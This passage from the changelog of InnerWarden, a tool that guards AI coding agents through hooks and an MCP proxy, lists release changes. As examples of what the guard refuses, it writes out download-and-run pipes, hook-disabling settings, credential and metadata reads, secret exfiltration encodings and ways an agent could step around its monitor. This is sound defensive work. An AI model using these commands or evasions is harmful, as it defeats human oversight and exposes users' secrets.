# Changelog

All notable changes to InnerWarden are documented here. This project
follows semantic versioning.

## 1.6.21 - 2026-12-28

You can now pause one agent with a single command, and InnerWarden Pro's
guardian reaches more of what your agents do.

### Pause one agent, keep the rest working

- `innerwarden pause <agent>` makes one agent's hook refuse every tool call it
  receives, in every mode, monitor included. Your other agents go on working,
  and your own prompt is never held.
- `innerwarden resume <agent>` lets it go on, from your own terminal.
  `innerwarden pause --list` shows who is paused.

### Your mode stays yours

- Installing, connecting or upgrading again keeps the mode each agent is in,
  and says so. Only a mode you ask for changes it.
- `innerwarden agents connect <name> --enforce` turns on one agent that is in
  monitor.

### With InnerWarden Pro's guardian on the same host

- **Claude Code's MCP calls go to the guardian too.** Once the guardian is on,
  a connected Claude Code gets the entry by itself, from its next session.
- **The MCP proxy asks the guardian** about the calls its own rules let
  through.
- **The guardian's refusal counts in monitor too**, on Claude Code, Codex,
  Gemini CLI, Hermes and OpenClaw. Monitor is about the free guard's own
  rules; the guardian follows the mode you chose for it in Pro.
- **With Pro 0.17.27, the question goes only to your Pro.** The hook checks
  the key Pro published on this host before it sends anything.
- `innerwarden agents guardian` shows, agent by agent, whether the guardian
  reaches it, and what is missing when it does not.
- In the default and strict modes, the hook accepts from your agents a short
  list of Pro's commands: the ones that read, and the set-up steps in our
  docs. The rest are yours, from your own terminal.

### Set up your work

- In the default mode, ask Claude Code for Rust, uv, Bun, Deno or nvm, and it
  can install it with the `curl` line its own site gives. You see the address
  it came from in the hook's warning. Other agents do not tell the guard all
  they run, so that line stays refused there, as in 1.6.20.
- Ask for several git work trees, and your agent can create them in one line,
  with each folder written out, and go on working in them.
- A line that writes a file from a here-document inside braces or parentheses
  is read as the shell reads it, and no longer refused for how it is spelled.
- Long shell scripts that a command runs are read faster.
- A Python file of up to 256 KiB that a command runs is read whole. One over
  64 KiB was refused as unread before.
- Ask whether an AWS profile is set up, and your agent can look for its name
  with `grep`, in the usual ways of writing it. The keys stay refused.
- A Python script your agent writes on the line may say `event.key` or
  `row.key`: an attribute is no longer taken for a private key file.
- Python that only reads and writes files may take the path of a folder
  `mktemp -d` just made.
- A script may clean up after itself with `trap 'rm -rf "$T"' EXIT` when
  `T` is the folder its own `mktemp -d` made, also when it downloads there.
- When a download handed to a shell is refused, the refusal says the one way
  to do it: save the script, read the whole file, run it with the same shell,
  in three calls.
- In Claude Code, Ollama's and K3s's official installers run with a warning, as
  those of rustup, uv, Bun, nvm and Deno do. With a variable or an option that changes
  what they fetch or start, with curl settings of your own, or while another
  command of the agent still runs, they are refused as any other script.
- The official installers run with a warning from a saved file too, as they do
  from their one line: saved from their own address, unchanged since, and run
  alone in the call, with no other command or edit of the agent running
  meanwhile or left running before. nvm's and Deno's are read as any script,
  and run with a warning on that reading.
- With InnerWarden Pro's guardian in enforce, the guardian is told when a
  command of your agent runs a script it saved with curl, wget or the like,
  and judges that run. A copy with the same bytes counts as the script itself,
  under any name.

### OpenClaw

- The plugins run the exact InnerWarden CLI you connected.
- `~/.openclaw/.env`, which the gateway loads at every start, is a guarded
  file.
- `innerwarden agents list` names the plugin and the mode it is in.
- InnerWarden Pro's second check has the time it has with the other agents
  (up to 10.5 s): the plugin waits 14 s for a screening, under the 15 s
  OpenClaw gives it, and tells the CLI so.
- A call held because the guardian has not read the whole session yet is said
  to be one to try again.
- An upgrade brings the plugin with it, and asks the gateway to load it. If it
  has not, `innerwarden openclaw status` says so.

### Your login files

- A line that makes `~/.profile` or another login file load a script of yours
  is refused only when that script ends the shell. One the guard cannot read
  yet runs, with a note.
- A script a login file loads can be edited as any other file. A write that
  would leave it ending the shell is refused.

### MCP proxy

- A private key that a tool call would send off this host is refused in the
  default mode, whichever tool carries it.
- Error messages from a server are read for hidden orders to the model, as
  its answers are.
- For Claude Code, the hook and the proxy share one record of what the
  session's results carried in.

### AI Jail

- On Linux, every jail runs its programs without root capabilities, also when
  root starts it.

### Upgrade

1. If this host runs InnerWarden Pro, update Pro to 0.17.27 first.
2. Run `innerwarden upgrade`, then `innerwarden status`.
3. For Codex, Gemini CLI and Hermes, run `innerwarden agents connect <name>`
   once. Then restart your agents, so they read the new set-up.
4. To turn on an agent that is in monitor, name it:
   `innerwarden agents connect <name> --enforce`, or `innerwarden enforce`
   for all of them.

## 1.6.20 - 2026-12-17

The hook's warning about a value that came from a tool result now names
what the result put in, not what you asked for, so your own file names do
not hold up ordinary work. Four more ways an agent could switch off or
step around the hook are refused in both postures. A list before a
redirected pipe is read as the shell reads it. Where InnerWarden Pro
runs the guardian on the same host, the hooks of Claude Code, Codex,
Gemini CLI, Hermes and OpenClaw ask it about the calls the rules let run;
without Pro nothing changes.

What changes for you:

- A value you named in a prompt of the session (a file, a path, a host in
  an address you wrote) is yours when a tool result repeats it: in the
  default posture the hook does not hold the line as "did not come from
  you". A line that carries your file and a file a page slipped in names
  the page's. In the strict posture, with `--block-review` and where agent
  profiles are in force the hold stays; only the value the warning names
  changes. What you named only ever takes the warning back: an agent
  profile's or an instance's allowance and the host's grant to start a
  program still read the line as carrying a value from a result, since an
  agent can write the record of your prompts itself.
- `/dev/null`, `/dev/stdin`, `/dev/stdout`, `/dev/stderr`, `/dev/tty` and
  `/dev/fd/<n>` are never a value from a result, and a file's name
  (`payments.env`, `build.tar.gz`) is read as a file, not as a host name.

Refused in both postures:

- A line that ends the shell (`exit`, `logout`, `exec` with a program, a
  `kill` of the shell itself) written by the shell into `~/.zprofile`,
  `~/.zlogin`, `~/.bash_profile`, `~/.bash_login` or `~/.profile`. Codex
  starts the guard's hook with your login shell, which runs these files
  first, so one such line ends every hook run before the guard answers,
  as one in `~/.zshenv` does. Any other line written there (a `PATH`,
  `brew shellenv`, an alias) runs as before, and the same files in a
  dotfiles folder are not read.
- An order written into an agent's instruction file whose name is spelled
  with quotes or a backslash inside it (`CLAU""DE.md`, `CLAU\DE.md`,
  `AGE''NTS.md`): the shell writes `CLAUDE.md`, and the order is now read
  as it is with the name spelled plainly.
- A `find` whose command copies what it matches into an agent's folder when
  no plain `-name` pins the names (`find /tmp/x -exec cp {} ~/.claude \;`,
  `-exec cp -t ~/.claude {} +`): it copies files of every name the folder
  holds, a `settings.json` among them, as `cp /tmp/x/* ~/.claude` does.
  `-name '*.md'` or `-name notes.md` copies run as before.
- Codex started with its `[features]` table set as an inline table that
  names hooks (`codex -c 'features={hooks=false}'`), as
  `-c features.hooks=false` already was.
- A git setting whose value git runs later as a program, set by `git
  config` (any scope, `--file`), handed by `git -c` or git's environment
  (`GIT_CONFIG_KEY_<n>`, `GIT_CONFIG_PARAMETERS`), or written into
  `.git/config`, `~/.gitconfig`, `~/.config/git/config`, a file one of
  them includes or links to (at every later write, whatever its name) by
  the shell (a `printf` read with its arguments), a file tool, a copy or a
  download: a `core.fsmonitor` that is not `true` or `false`, or a
  pager, editor, ssh command, filter, diff or merge driver, `!` alias or
  credential helper, or gpg program that is code, a download or a script
  or program from the project or a temporary folder (`bash x.sh` too),
  a hooks folder in `.git` or a temporary folder, and an included file
  that sets one. The next `git status` or `git log`
  runs it unscreened. Ordinary programs (`vim`, `code --wait`, `less -R`,
  `delta`, `ssh -i <key>`, `git-lfs`) and husky's `core.hooksPath .husky`
  run as before. A shell line that may write into one of these files,
  after a `cd` too, runs only when the text it writes there is read whole
  as a literal (no substitution, no variable the line does not set, no
  download, pipe from another program or edit in place) and passes.
- A `git clean` with `-x` or `-X` (`-fdx`, `-xdf`, `--force -x`, `-i`
  answered from the standard input, an alias, in a `bash -c` or a script
  the line runs), which removes what the project's
  `.gitignore` keeps out of git, a `.env` or local data among it, when
  you did not ask for it this session. Where a prompt of yours asks for it
  (`git clean -fdx`, "remove the ignored files", "limpa tudo que o git não
  rastreia") it runs as before; a clean without `-x` or `-X` runs as
  before.

A list before a redirected pipe is read as the shell reads it:

- `cd x && node --version && npm test 2>&1 | tail -20`, and the same with
  `python3 --version` and `pytest`, were refused as "shell data is
  structurally fed into a code interpreter" since 1.6.18. Bash binds the
  pipe tighter than `&&`, so only the last command's output goes to
  `tail` and `node --version` reads nothing. Nothing in the first element
  of a pipeline is now read as a reader of the pipe, however that element
  is built, and the pipe need not end the list.
- A pipe written after a here-document belongs to the command the
  here-document is given to. When that command downloads or names a file,
  every command of the pipeline is fed it: `curl -s x <<EOF | sh`,
  `wget -qO- x <<EOF | (bash)` and `cat f <<EOF | python3` are refused, as
  `cat f | python3` is. A command that only passes the here-document on is
  read as before.
- `exec` with nothing to run and a file or a substitution as standard
  input (`exec < f`, `exec 0< f`, `exec < <(curl -s x)`) gives the rest of
  its shell or group that input, so a later interpreter that reads its
  input as code is refused, with or without a pipe after the group.
  `/dev/null` feeds nothing.

A popular package is not a look-alike of another popular one:

- `pip install parse` was held as a look-alike of `parso`, and the same
  happened to other real packages one letter from a listed one. The list
  the typosquat check measures against now holds every name of five or
  more letters one edit from a listed name that ranks among the most
  downloaded of its registry (above where 95% of the list's own names
  rank), repeated until a round finds no new name: 16 PyPI names
  (`parse`, `parsel`, `patsy`, `authlib`, `cattrs`, `pycryptodomex`,
  `psycopg-binary` among them) and 19 npm names (`safer-buffer`,
  `enquirer`, `gaxios`, `trough` among them). Installing one is an exact
  match. A name one letter from a newly listed one (`npx safer-bufer`,
  `pip install dparse`) is now named as its look-alike and held for
  review, as every typosquat is. The check itself is unchanged.

With InnerWarden Pro on the same host:

- While Pro's guardian is on (Pro keeps
  `/run/innerwarden/second-floor.json`), the hooks of Claude Code, Codex,
  Gemini CLI and Hermes and the OpenClaw plugin ask it about every call
  the rules let run, with a bounded wait, and refuse a call it refuses,
  with its reason for the agent. A call the rules refuse is never asked
  about, an answer that is not a refusal changes nothing, and in monitor
  a refusal is only said and recorded. No agent ever waits for a person.
- While it is on, `innerwarden agents connect` and the new
  `innerwarden agents second-check` add the line Codex, Gemini CLI and
  Hermes run after a tool, which tells Pro the call ran; with it off the
  line is taken out. A host without Pro gets neither line nor request.
- Claude Code's MCP tool calls (`mcp__<server>__<tool>`) are asked too.
  Claude Code runs its hook only for the tools its entries name, so while
  the guardian is on `innerwarden agents connect claude-code`,
  `innerwarden agents second-check` and the rewire an upgrade runs add one
  entry of their own (matcher `mcp__.*`, the same command and mode as the
  Bash hook) and change nothing else of the file; with it off the entry is
  taken out. `innerwarden status` says when it is missing (`second floor
  off for MCP calls`). Codex CLI, Gemini CLI and Hermes already hand the
  hook every tool call, their MCP calls included. An MCP call is read by
  the rules as any other call the hook is handed, and never waits for a
  person.
- While the guardian is on, `innerwarden status` says when Claude Code's
  hook was set up before hooks named their agent (`second floor off: hook
  without --agent`): such a hook never asks it. `innerwarden agents connect
  claude-code` in the same mode names it; background setup and upgrades
  never rewrite a working hook to add the name.
- The OpenClaw plugin passes the agent's and the session's id to the CLI;
  `innerwarden upgrade` replaces the plugin 1.6.19 installed.

Dependencies:

- rustls 0.23.48, ureq 3.6.0, sha2 0.11.3, fs4 1.1.1, rcgen 0.14.11,
  windows-sys 0.101, jsonschema 0.64.1, fancy-regex 0.21.0. ureq 3.6 makes
  aws-lc-rs, a C library, its default TLS provider; InnerWarden keeps the
  pure Rust *ring* provider it has always used, handed to every HTTP
  client, so the binaries still build without a C toolchain and TLS is
  unchanged.

## 1.6.19 - 2026-12-05

The guard reads what a line does with a secret, with an agent's settings
and with what it downloads, before it runs. A private key or cloud
credentials handed to any program, or read in a line that runs later, are a
secret read. An agent's settings rewritten by any writer, or handed to
Claude Code as a file, are refused when they take the guard's hook away. A
git alias is read where it runs, the cloud metadata service under any
spelling of its address, and what `eval` runs as a line. A download from a
host the session did not name runs with a warning; downloading and running
it is refused.

What changes for you:

- A private key or the account's cloud credentials handed as an operand to
  any program, put on its standard input, named by a `file://` address, or
  read in a line ssh runs from its settings, rsync's remote shell or PS4
  under tracing, are a read of the file, decided as the read written out.
  A program that only looks at the name or attributes (listing,
  permissions, digests, moves, ssh's own key use) reads nothing.
- A key used through an array of ssh options (`ssh "${K[@]}" host`), `cmp`
  without `-l` or `-b`, and a `.env` loaded for the commands after it to
  use (with every variable exported, or named by the command that uses it,
  a here-document's code handed the value included) are not reads of the
  file. A value printed after the load, `env`, `printenv`, a network
  client handed a value the line did not write out (`curl -d "$SECRET"`,
  the environment on its input), or code that reads the environment, runs
  a program or prints what it was handed still is. A client handed only
  what the line set to written text (`H="x-api-key: k"; curl -H "$H"`)
  sends nothing of the file. One read of a secret is charged once. A
  secrets file named in the line `ssh` runs on another host is named as a
  read outside the project, as a warning that never weighs: that reading
  takes `.env` in a search pattern for a read and tells no value that
  leaves from a key's name, so the verdict stays the one 1.6.18 gave.
- The strings of code that opens and runs nothing, and text a line only
  writes to a file, are data: a list of example paths a script only
  counts reads no other process's environment, and a URL in such text is
  no download. A file a here-document wrote that code loads and runs
  (`exec(open(F).read())`, `runpy.run_path(F)`) is read as that code, as
  `python3 F` is. Text a function of the line only prints or serializes
  (`printf`, `jq`, `python3 -` that prints JSON) is data; one whose body
  hands it to `eval`, a shell or `ssh` runs it. A URL only in text the
  shell reads as data (a comment, a commit message) is no download. A socket that only connects is no fetch. A download piped
  into a script of the project warns as before. `curl -k>out` and
  `--output-dir>log ~/.ssh` are read as the option and the redirection.
- Every check added in this release reads a line through one reading of
  where its text flows: text a function only prints or logs, text written
  into a file no step of the line runs and no value of which reaches what
  runs (one only read, by `cat`, `wc`, `jq` or `json.load`), a
  here-document only counted or hashed, a line `ssh` runs that only
  prints, and the strings of code that runs nothing are data, however the
  line is in doubt (a function of its own, a script sourced or run, the
  search path changed); text handed to `eval`, a shell, `ssh` or `source`,
  a file a step runs, loads, imports, copies or appends where it runs on
  its own, a file `git` includes, and a value the line reads back from a
  file and runs (`read`, `mapfile`, `$(cat F)`, `printf -v` then `eval`,
  code that hands a CSV or YAML value to a shell) are read where they run.
  A file runs only where a step of the line runs it, outside the file's
  own text: by its path in a command's place, handed to a shell or an
  interpreter, sourced, loaded as code, or copied where it runs on its own
  or run under the copy's name, its name matched as a whole path. The
  file's own text (a header comment that names the script, `init` inside
  `initramfs`), `chmod +x`, and a path written out from the root or under
  a hidden folder run nothing, and `ExecStart` in a service unit is no
  call of code. What the reading cannot decide is data: a new check
  refuses more than the previous release only where a flow to what runs
  is proved. The
  checks the previous release had read every
  line exactly as they did there: nothing this reading finds is taken from
  them. Inline code runs what it downloads only where the downloaded value
  reaches what runs: a check of a local service in one function and a
  fixed command in another is not a download run. Code loaded with
  `exec(open(F).read())` keeps the verdict the previous release gave it,
  and is never held harder than `python3 F` above that. A loop over
  `/proc` that reads each process's environment is gathered as such. The
  reading takes time linear in the length of the line.
- An agent's settings edited in place by `yq -i`, gawk's `inplace`, `ex`,
  `vim -es` or `ed`, written by `uniq IN OUT` or by what `find -exec` runs,
  or handed to Claude Code with `--settings` or `--managed-settings`, are
  refused in both postures when they switch the hooks off or empty them, as
  `sed -i` on the same file is.
- A `!` git alias's line is read where it runs, however the line gives git
  the setting (`-c`, `git config`, the `GIT_CONFIG_*` variables,
  `--config-env`), and is decided as the line typed out.
- The cloud metadata service is matched under every spelling of its address
  (decimal, hex, octal, mixed parts, IPv6-mapped, GCP's short name, a
  trailing dot). The credentials of EC2, GCP, ECS, EKS Pod Identity and
  Alibaba's RAM role are in the high-certainty class, refused in both
  postures.
- Another process's environment read through `/proc` over many processes,
  or searched for a secret, is refused in both postures. One process's
  environment read whole, or a walk into `/proc/<pid>/root`, is a deny the
  default posture runs with a warning.
- With Claude Code, the hook reads the session record it is handed: the
  person's prompts and the tool results. A download from a host neither of
  them named runs with a warning in both postures; downloading and running
  it is refused in both. A host the session named, a local or private host,
  and other agents keep their verdicts.
- What `eval` runs is read as a line, as `sh -c` is. A line handed through
  more levels of shells than the guard reads, that fetches and runs code,
  is refused in both postures.
- Build tools' settings in the root's home (`gradle.properties`, an init
  script) written by a file tool run with a warning in the default posture
  and stay refused in strict. Settings that download and run code are
  refused in both.
- A line connected with `--strict` (it carries `--block-review`) refuses
  every review but one: a review raised only because a download comes from
  a host the session did not name runs with a warning, as in the default
  posture. Downloading and running stays refused everywhere.

OpenClaw's own tools start in the default posture, as every other agent
does. Before, `innerwarden agents connect openclaw` laid the
`innerwarden-guard` plugin in monitor, which refused nothing, not even the
high-certainty class, until you ran `innerwarden enforce`.

- A new connect lays the plugin in `default`: a hard secret read,
  destruction of the system, a home or a cloud resource, the guard taken
  down, a reverse shell, the machine's credentials from the cloud's
  metadata service, a library preloaded from a temp folder and download and
  run are refused ("Refused by InnerWarden."); every other deny or review
  runs and is recorded as `would_block`. Nobody is asked: the verdict is the
  hook's in the default posture for the same command.
- `agents connect openclaw --strict` lays `strict`, which refuses every
  deny and every review, as `--strict` wires the other agents' hooks.
  `--monitor` still records only, and `innerwarden enforce` still refuses
  every deny and asks you about a review.
- A plugin laid in monitor by an earlier release stays in monitor through
  the upgrade (the plugin's files are brought up to this version's, its mode
  is left as it is), and so does any mode you chose: a connect that names no
  mode keeps it.
- `innerwarden status` and `innerwarden openclaw status` say the plugin's
  mode and what it refuses.

The MCP proxy runs the ordinary work with a read-only catalogue server:
list what it holds, ask by what it listed, read its long answers.

- A key the server listed (a category, a tactic, a surface: words joined by
  `_` or `-`, no digit, no dot), handed back whole to a tool of the same
  server that only looks it up, is an alert, not a refusal. The same key
  handed to a tool that writes, sends, pays or runs, a key an injected part
  named, an id or a token (anything with a digit), a dotted login and a key
  in an argument that names a person or an account refuse as before.
- An answer that describes what an attack makes an agent do ("poisoned
  tools may cause an agent to ... conceal actions from the user") is not
  read as an order to the model. The same words said to the reader, or
  after an imperative verb, still are.
- The proxy reads 256 KiB of an answer, up from 64 KiB, so a catalogue's
  longest answers (68 to 116 KB measured) reach the client whole. In a mode
  that blocks, an answer of one JSON document past that is refused with an
  error that says why, instead of handed on cut with a note glued after it.
  Plain text past it is cut as before.

A verdict says what its rules map to, in the frameworks an auditor reads:
the MITRE ATLAS techniques and tactics, MITRE ATT&CK, the OWASP Top 10 for
LLM and for agentic applications, the NIST AI RMF subcategories, and the
CoSAI controls that mitigate it with the personas that own each control.
A `frameworks` block sits beside the verdict in a proxy refusal, in the
record (the ATLAS ids and the NIST subcategories of each decision), in the
report to the local agent and in `check --json`. It is a label: no verdict,
risk or warning changes, and a verdict that maps to nothing serializes as
before.

- The table is generated by `scripts/gen-frameworks.py` from two pinned
  sources, both Apache-2.0: MITRE ATLAS data v2026.10 and the CoSAI Risk
  Map at a fixed commit (ATLAS technique, CoSAI risk, CoSAI control, NIST
  AI RMF). A test holds the table to the script; credits are in NOTICE.
- A technique ATLAS has moved since a rule was written (`AML.T0057`, now
  `AML.T0085.002`) resolves to where it is now and says so.
- The guard's own rules are mapped by hand where the technique is clear
  (14 of them, each with why); the rest are left without one, never guessed.
- Measured on the rules today: 83 rules name an ATLAS technique; 63 map to
  NIST AI RMF MEASURE and 47 to MAP (none to GOVERN or MANAGE); 20 resolve
  to no NIST subcategory because the pinned CoSAI map gives none for their
  techniques. MCP verdicts carry the block.

MITRE ATLAS and ATT&CK are trademarks of The MITRE Corporation; InnerWarden
is not affiliated with MITRE, NIST, OWASP or CoSAI.

A secret the agent read from `.env` (or another secret file) does not
leave through an MCP tool call in another spelling.

- Once the agent read a secret file, through its shell or through a tool
  the proxy relays, a later MCP call that carries one of the file's values
  is refused under `AG-SECRET-OUT`, in every mode that blocks: as written,
  URL-encoded, in base64 (standard or url-safe, padded or not) or in hex,
  through `fetch_url`, `send_email`, `http_post` or any other tool.
- Only values that can be told from ordinary text are kept: under a name
  that says it is a secret (`TOKEN`, `PASSWORD`, `KEY`, `DSN`...), 8 bytes
  or more; under any other name, 16 bytes or more of mixed characters. A
  link without a password, a path, a host name, an e-mail address and a
  template's values (`.env.example`) are not secrets.
- Values are kept as keyed fingerprints, never as text: in the proxy's
  memory, and for a read through the shell in a file of the session under
  `~/.config/innerwarden/secret-reads/` (0700, the key 0600). Claude Code
  hands its MCP servers the session id; for other agents only reads the
  proxy relays count.
- `cat .e*` (a pattern the project folder matches to `.env`) and `source
  .env` or `. ./.env` are decided as `cat .env` is, in each posture.

An agent's settings rewritten by any writer, or a settings file handed to
Claude Code, cannot take the guard's hook away. Each is refused in both
postures, as `sed -i` on the same file is.

- An edit in place by `yq -i` (and `--inplace`, `--in-place`), by gawk's
  `inplace` library (`-i inplace`, `--include=inplace`, `@include
  "inplace"` in the program) and by a scripted editor (`ex`, `vi`, `vim`,
  `nvim`, `view`, `ed`) writes each file it names, its script's included.
- `uniq IN OUT` writes `OUT`; a `uniq` with an output operand is read as a
  writer, not as only showing text.
- What `find -exec` (and `-execdir`, `-ok`, `-okdir`) runs is read as a
  command, with each path the search may match in place of `{}`: `find
  /tmp/s.json -exec cp {} ~/.claude/settings.json \;` is that `cp`. Any
  program but a short list of readers (`cat`, `grep`, `jq`, `sha256sum`,
  `stat`...) may change what it is handed, so a search that runs one from
  above an agent's settings counts as changing them.
- `claude --settings FILE` and `--managed-settings FILE` read the file
  where Claude Code will: from the folder the command runs in, the folder a
  `cd` of the line goes to, or the home. Settings that switch hooks off or
  empty them are refused as the same text given inline is. A file the
  guard cannot read before Claude Code runs (not there, a link, not a
  regular file, larger than 1 MiB, a path the shell builds, or a file the
  same line names again and may write first) is refused, with a message
  that says to write the file in a call of its own and hand its path as
  written.

The dashboard is one for Community and Pro: the kit carries the screens
both share, and Pro composes its screens on top.

- Protection follows the host's verdict when the host sends one, so
  Overview and Protection give the same counts, the same "need you" and the
  same "Your step". A control that is not on reads "Turn it on" with its
  command. A control that watches by choice offers the block step. A step
  names only stages that apply to its control. Hosts that send no verdict
  keep the reading they had.
- An exception's undo is a sentence, and an exception list the host did not
  send is not shown as empty.
- Screens past the first view load when they open, and the bundle has two
  size ceilings held by a test: what loads before the first screen, and the
  whole bundle.

## 1.6.18 - 2026-12-02

No answer of the hook leaves an agent waiting for a person. A review outside
the high-certainty class runs, is recorded, and the agent shows the person
one line, in both postures; a review of the class (download and run, a
secrets file outside the project) is refused with its reason, and the agent
goes on. Before this release an enforcing hook in the strict posture put
every review to the person (Claude Code's permission prompt, Hermes'
approval gate) or refused it, so an agent nobody was watching stopped on
its first review.

What changes for you:

- A new install has the default posture, as in 1.6.16 and 1.6.17: it
  refuses only the high-certainty class, and every other deny or review
  runs with a warning.
- An install wired before 1.6.16 was kept in the strict posture on upgrade.
  It still refuses every deny, as it always did, and its reviews run with a
  warning again, as they did up to 1.6.15.
- A line connected with `--strict` (it carries `--block-review`) refuses
  every review, as before.
- An oversized file write whose content the hook cannot read runs with a
  warning instead of asking; its path is still judged first. An Antigravity
  tool the guard does not read is refused with its reason instead of
  asking, because the guard cannot see what it does.

`innerwarden status` says the posture in force and what it refuses. To move
a strict install to the default posture, run in your own terminal
`innerwarden agents connect --guard`; to refuse every review, run
`innerwarden agents connect --strict`.

## 1.6.17 - 2026-11-30

A script file a line runs is read and judged as the code it runs. A file a
Python, Node, Ruby, Perl, PHP or Lua interpreter runs is read as code: its
acts as the shell commands that do the same, its comments and strings as
text. In the default posture what is read from a file refuses only in the
high-certainty classes, and a file the hook cannot read in its time is
judged by its line, never refused for the time. A here-document an
interpreter runs is read as its code too, so the text in its strings and
comments is data. The acts of inline code are the shell's acts: a removal, a
write, a signal, a fetch or an upload in Python, Node, Ruby, Perl, PHP or
Lua is judged as the shell command that does the same. Destroying what the
system needs is refused in both postures: the accounts and passwords, the
sudo rules, the authentication modules, the trust store, `fstab`, `/boot`
and the system's programs, stopping `sshd`, and a startup alias or function
that replaces `sudo`, `su`, `passwd` or `ssh`. A cloud resource destroyed is
refused, and an attack's words written as data are held for review.

The guard's own checks read a line as the shell runs it: text that speaks of
the guard is no act on it, and the guard's name in a folder, a package or a
message is not the guard. The ssh client's own configuration and the key it
signs in with are its use, and the line ssh runs on another host is judged
as that line. `uvx` and `uv tool run` with `python` name uv's own
interpreter.

The MCP proxy judges a call by where its values came from. A value the
person typed, or one a call carries for an act the prompt names, runs with a
warning where the hook warns; a link an answer named, read back by a tool
that only reads, is an alert; a payment, a message or a share is told apart
by where it goes. A message that names a time, a SQL write with a condition
on its rows, a folder made under a home and a code runner whose own
description says it runs in a sandbox are judged by where they act. Where
InnerWarden Pro runs on the same host, the proxy also asks its model about
the tool descriptions a server lists. The hook keeps the origin a value had
in the call when a tool's result gives it back (a path written, a text
edited, a task stopped), and a REPL result is not tainted by the agent's own
script.

`innerwarden contain`'s factory jail keeps the person's posture, hides the
home's credentials by class with `~/.config` read-only, and opens outgoing
TCP only to the ports the agent declares: 443, the port of a proxy setting
or a `*_BASE_URL`, OpenClaw's gateway and each `--allow-port N`;
`--allow-net` opens every port. A verb whose output reader goes away ends
quietly, while the hook, the MCP proxy and the talk with Codex keep their
answers. The guard never opens a file of a folder of credentials. Release
signatures are verified on `curve25519-dalek` 5.1.

## 1.6.16 - 2026-11-26

Cursor and the Antigravity CLI are screened through their own hooks, and MCP
servers reached by URL now go through the proxy. A new install starts in a
default posture that refuses what the guard is highly certain of and records
the rest; `--strict` refuses every deny and every review. Lowering the guard
needs a person at a terminal, and every change of its mode is recorded and
announced. The MCP proxy reads an order to the assistant by its shape and
refuses a payment, a message, a share or a delete that carries a value a
server said. Every destination a tool result names stays in the session's
taint, and a file write too long for the hook to read is judged by its
path. A command behind a launcher, a shell's `-c` script past its options
and a `--`, and an order in a skill or a custom prompt are read as the
command or the instruction file they are. In a mode that blocks, the MCP
proxy holds back what it does not read, and drops a refused call that has
no id. What the guard changes or loses reaches a person once, and the hook
answers under resource limits lowered for it. The AI Jail keeps what runs
as you next out of a jailed program's reach. Alerts and the second opinion
read their settings only from your own home.

The hook in monitor refuses one thing: a write into the guard's own
configuration (`~/.config/innerwarden`: `notify.toml`, `posture`,
`suppress.toml`, `guard.toml` and the rest of the folder), by a shell line
or by the agent's file tool, recorded as refused. It changes what the guard
decides and who hears of it, as lowering the guard does. Everything else in
monitor is still only recorded. Starting an AI agent with `IW_NOTIFY_CONFIG`,
`IW_LLM_CONFIG` or `XDG_CONFIG_HOME` named elsewhere is refused as starting
it with its hook moved, so a child agent's alerts reach the same person.

On Gemini CLI that monitor refusal is a refusal too: the line
`agents connect gemini --monitor` writes passes the refusal on and still
lets the call run when the guard is gone or cannot start; run `innerwarden agents connect gemini --monitor` once to replace
the line an earlier version wrote. An order written into Claude Code's
custom commands or subagents (`.claude/commands/*.md`, `.claude/agents/*.md`)
is read as one written into `CLAUDE.md`, and so is a file an instruction
file imports with `@path`. The guard's state folder (`~/.local/state/innerwarden`)
is held as its configuration folder is, in every mode. An order written into
Claude Code's skills (`.claude/skills/<name>/SKILL.md`, in a project or the
home) or Codex's custom prompts (`~/.codex/prompts/*.md`) is read as one
written into `CLAUDE.md`. A shell's `-c` script
written after its options and a `--` (`bash -c -x -- LINE`, `sh -c -- LINE`)
is read as the script it is, as the shell runs it, and `timeout -- 5 CMD`
runs `CMD`. A command run behind a launcher that only runs another one is
judged as the command alone, read past the launcher's own options:
`runuser -u`, `flock`, `setpriv`, `chroot`, `unshare`, `nsenter`,
`prlimit`, `pkexec`, `ionice`, `taskset`, `chrt`, `systemd-run`, `stdbuf`,
and macOS `caffeinate` and `arch`, a download piped into a shell behind
them too.

`innerwarden --version`, the hint that points `setup`, `dashboard`, `upgrade`
and `uninstall` at the host layer, and `innerwarden openclaw status` name the
host install on the machine by what it has: InnerWarden Pro only where a
licence file is at `/etc/innerwarden/license.key`, the host install's free
tier where none is. The host installer installs `innerwarden-ctl` with or
without a licence, and a host installed without one was told "InnerWarden Pro
is installed here".
`innerwarden host` without a command, and its line for a host CLI that could
not run, name the layer the same way, and the line `openclaw status` and the
approval card show from the host install says InnerWarden Pro only where the
host install reported a valid licence; so does its next step for the
Execution Gate. `--help` and `host --help`, which cannot read the licence,
name the host layer without a tier, and so do the words the hook, `contain`,
`serve`, `status` and a profile change say about the host install (the host
refuses to admit a jail for want of a licence, and that refusal said
"InnerWarden Pro on this host did not admit this jail").

The dashboard names the host install the same way. The line at the foot of
Protection says InnerWarden Pro only where a licence is; on a host installed
without one it names the host install's free tier, and where the licence
could not be read, or an older dashboard server does not say, the host
install with no tier. `/api/meta` carries `host_install` (`pro`,
`free_tier`, `unknown`) beside `active_defence_installed`, from the same read
the CLI uses. The words on a decision the host made name the host install
without a tier: a recorded decision does not say which licence decided it.

git commands are read on the work tree git itself uses: the one the line
names (`--work-tree`, `GIT_WORK_TREE`, `-c core.worktree=`, `--config-env`,
`GIT_CONFIG_KEY_<n>` with `GIT_CONFIG_VALUE_<n>`), else the `core.worktree`
in the repository's config, else the folder that holds its `.git`, found
from the folder the agent's command runs in (the hook payload's, not the
hook's own), a repository made earlier in the same line (`git init`,
`git clone`) counted as found. Where that work tree is one of the guard's
places (its folders, the agent settings that load it, its program), is
inside one or holds one (the home, or a folder above it), only verbs that
leave the work tree as it is pass (`status`, `log`, `diff`, `show`,
`add`, `commit`, `fetch` and the like). Any other verb is refused: one
that puts back what the repository tracks (`checkout`, `restore`,
`reset --hard`, `stash`, `read-tree -u`, `checkout-index`, `rm`, `mv`,
`pull`, `merge`, `rebase`), one that removes untracked files (`clean`,
`stash -u`), an unknown verb and an alias (from `-c`, the repository's
config or the user's). The one way through is paths that keep the verb out
of the guard's places (`checkout -- .bashrc`). The hook does not read what
the repository tracks (its index, objects or packs): that is input an
attacker shapes, and reading it was found to let a line run.
`git config core.worktree` pointing into the guard's folder is refused. A
step of the line that writes a `.git`, a `gitdir` or a `core.worktree`
(`git config core.worktree`, a redirection, `ln`, `cp`, `git worktree`)
leaves the work tree of the git commands after it unknown, and a verb that
writes is refused. `push` to a repository on this machine whose work tree
reaches the guard's places is refused. The files still read (a `.git`
file, a repository's config, its `commondir`) are read only as regular
files, not links, of at most 64 KiB; one that cannot be read so counts as
